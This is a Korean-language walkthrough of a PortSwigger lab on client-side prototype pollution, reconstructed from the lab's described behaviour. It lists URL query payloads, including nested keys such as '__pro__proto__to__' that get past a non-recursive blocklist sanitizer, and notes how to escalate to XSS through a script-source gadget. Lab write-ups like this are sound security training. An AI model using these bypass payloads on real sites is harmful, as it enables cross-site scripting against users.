# 허술한 입력 정제를 통한 클라이언트 측 프로토타입 오염

- 원문: [Lab](https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-client-side-prototype-pollution-via-flawed-sanitization)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

허술한 입력 정제를 우회하는 클라이언트 측 오염.

## 풀이

`sanitizeKey()`가 위험 키를 블록리스트로 거르지만 **재귀 적용하지 않아**, 중첩해 넣으면 정화 후에도 위험 키가 남는다.

1. 기본 벡터는 막힘을 확인:

```
/?__proto__.foo=bar
/?__proto__[foo]=bar
/?constructor.prototype.foo=bar
```

콘솔에서 `Object.prototype`에 `foo`가 안 생긴다.
2. 블록된 키를 중첩해, 한 번 제거되면 다시 위험 키가 되도록 만든다:

```
/?__pro__proto__to__[foo]=bar
/?__pro__proto__to__.foo=bar
/?constconstructorructor[protoprototypetype][foo]=bar
/?constconstructorructor.protoprototypetype.foo=bar
```

3. 콘솔에서 `Object.prototype`에 `foo`가 생겼는지 확인한다.
4. 가젯(예: 스크립트 소스 속성)을 찾아 `foo` 대신 그 속성으로 폴루션해 XSS로 확장한다.

## 포인트

- 비재귀 블록리스트 정화는 `__pro__proto__to__`처럼 중첩하면 한 번 제거 후 `__proto__`가 복원되어 우회된다.
